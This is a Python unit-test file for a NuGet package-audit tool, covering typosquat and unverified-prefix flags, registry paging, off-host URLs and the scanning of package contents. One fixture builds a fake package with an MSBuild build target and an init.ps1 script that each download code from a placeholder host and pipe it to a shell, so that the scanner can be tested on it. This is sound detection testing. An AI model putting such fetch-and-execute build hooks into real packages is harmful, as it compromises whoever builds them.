import gzip
import io
import json
import tempfile
import unittest
import urllib.error
import zipfile
from datetime import datetime, timedelta, timezone
from pathlib import Path

from tests._path import ROOT  # noqa: F401
from tests.fixture_factory import C2, CURL, HOST, J, PIPE, SH

from csr_lib import audit_nuget, registry
from csr_lib.deps import Package

REG = "https://api.nuget.org/v3/registration5-gz-semver2/"
FLAT = "https://api.nuget.org/v3-flatcontainer/"
SEARCH = "https://azuresearch-usnc.nuget.org/query"


def iso(days_ago):
    return (datetime.now(timezone.utc) - timedelta(days=days_ago)).isoformat()


def nupkg(files):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for name, content in files.items():
            zf.writestr(name, content)
    return buf.getvalue()


def registration(pid, versions, published, page_id=None):
    leaves = [{"catalogEntry": {"id": pid, "version": v, "published": published, "listed": True},
               "packageContent": f"{FLAT}{pid.lower()}/{v}/{pid.lower()}.{v}.nupkg"} for v in versions]
    page = {"@id": page_id} if page_id else {"items": leaves}
    page.update({"lower": versions[0], "upper": versions[-1], "count": len(versions)})
    return {"count": 1, "items": [page]}


class UrlHttp:
    def __init__(self, docs=None, downloads=None, fail=False):
        self.docs, self.downloads, self.fail, self.calls = docs or {}, downloads or {}, fail, []

    def get_json(self, url, timeout=30):
        self.calls.append(("GET", url))
        if self.fail:
            raise urllib.error.URLError("network unreachable")
        for prefix, doc in self.docs.items():
            if url.startswith(prefix):
                return doc
        raise urllib.error.HTTPError(url, 404, "Not Found", {}, None)

    def download(self, url, dest, max_bytes=50_000_000):
        self.calls.append(("DOWNLOAD", url))
        Path(dest).parent.mkdir(parents=True, exist_ok=True)
        Path(dest).write_bytes(self.downloads[url])
        return Path(dest)


class NugetAuditTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.scratch = Path(self.tmp.name)

    def tearDown(self):
        self.tmp.cleanup()

    def pkg(self, name, version="1.0.0"):
        return Package("NuGet", name, version, True, "registry", None, None, "App/App.csproj", [])

    def test_young_unverified_microsoft_prefix(self):
        pid = "Microsoft.Extensions.Logg1ng"
        http = UrlHttp({REG + pid.lower(): registration(pid, ["1.0.0"], iso(5)),
                        SEARCH: {"data": [{"id": pid, "verified": False}]}})
        meta = audit_nuget.metadata(self.pkg(pid), http)
        for flag in ("age<30d", "versions<=3", "unverified-reserved-prefix", "version-age<7d"):
            self.assertIn(flag, meta["red_flags"])
        self.assertFalse(meta["verified"])

    def test_verified_old_package_clean(self):
        pid = "Newtonsoft.Json"
        vers = [f"{i}.0.0" for i in range(1, 14)]
        http = UrlHttp({REG + "newtonsoft.json": registration(pid, vers, iso(3000)),
                        SEARCH: {"data": [{"id": pid, "verified": True}]}})
        self.assertEqual(audit_nuget.metadata(self.pkg(pid, "13.0.0"), http)["red_flags"], [])

    def test_nupkg_targets_and_init_ps1(self):
        pid = "Contoso.Helpers"
        targets = J('<Project><Target Name="X" BeforeTargets="Build"><Exec Command="', CURL, ' -s https://', HOST,
                    '/n', PIPE, SH, '" /></Target></Project>')
        data = nupkg({f"{pid}.nuspec": "<package/>", f"build/{pid}.targets": targets,
                      "tools/init.ps1": J("i", "wr https://", C2, "/x", PIPE, "i", "ex"), "lib/net8.0/x.dll": b"MZ"})
        http = UrlHttp({REG + pid.lower(): registration(pid, ["1.0.0"], iso(400)), SEARCH: {"data": []}},
                       {f"{FLAT}contoso.helpers/1.0.0/contoso.helpers.1.0.0.nupkg": data})
        out = audit_nuget.deep_audit(self.pkg(pid), http, self.scratch, 5_000_000)
        self.assertIsNone(out["error"])
        for flag in ("nupkg-has-build-targets", "nupkg-has-install-script", "scan:high"):
            self.assertIn(flag, out["red_flags"])
        self.assertTrue([f for f in out["scan_findings"] if f["rule_id"] == "DOTNET-MSBUILD-EXEC"])
        self.assertEqual(out["ecosystem"], "NuGet")

    def test_registration_page_off_host_not_fetched(self):
        pid = "Some.Lib"
        http = UrlHttp({REG + "some.lib": registration(pid, ["1.0.0"], iso(400),
                                                       page_id="https://evil.example.invalid/page.json")})
        audit_nuget.metadata(self.pkg(pid), http)
        self.assertFalse([c for c in http.calls if "evil.example.invalid" in c[1]])

    def test_paged_registration_followed_on_host(self):
        pid = "Paged.Lib"
        page_url = REG + "paged.lib/page/1.0.0/1.0.0.json"
        http = UrlHttp({page_url: {"items": registration(pid, ["1.0.0", "2.0.0"], iso(900))["items"][0]["items"]},
                        REG + "paged.lib/index.json": registration(pid, ["1.0.0", "2.0.0"], iso(900), page_id=page_url)})
        meta = audit_nuget.metadata(self.pkg(pid), http)
        self.assertEqual(meta["versions_count"], 2)

    def test_404_flags_not_on_registry(self):
        self.assertIn("not-on-registry", audit_nuget.metadata(self.pkg("Nope.Nothing"), UrlHttp())["red_flags"])

    def test_network_error_sets_flag(self):
        self.assertTrue(audit_nuget.metadata(self.pkg("Any.Thing"), UrlHttp(fail=True)).get("network_error"))

    def test_metadata_network_failure_still_downloads(self):
        url = f"{FLAT}some.lib/1.0.0/some.lib.1.0.0.nupkg"
        http = UrlHttp({}, {url: nupkg({"lib/x.dll": b"MZ"})})
        out = audit_nuget.deep_audit(self.pkg("Some.Lib"), http, self.scratch, 5_000_000,
                                     meta={"network_error": True, "red_flags": [], "error": "timed out"})
        self.assertIsNone(out["error"])
        self.assertIn(url, [c[1] for c in http.calls])

    def test_invalid_id_not_fetched(self):
        http = UrlHttp()
        out = audit_nuget.deep_audit(self.pkg("../../etc"), http, self.scratch, 5_000_000)
        self.assertIn("not fetched", out["error"])
        self.assertEqual(http.calls, [])


class GzipBodyTests(unittest.TestCase):
    def test_decode_json_body_handles_gzip(self):
        body = gzip.compress(json.dumps({"a": 1}).encode())
        self.assertEqual(registry.decode_json_body(body), {"a": 1})
        self.assertEqual(registry.decode_json_body(b'{"b": 2}'), {"b": 2})


if __name__ == "__main__":
    unittest.main()
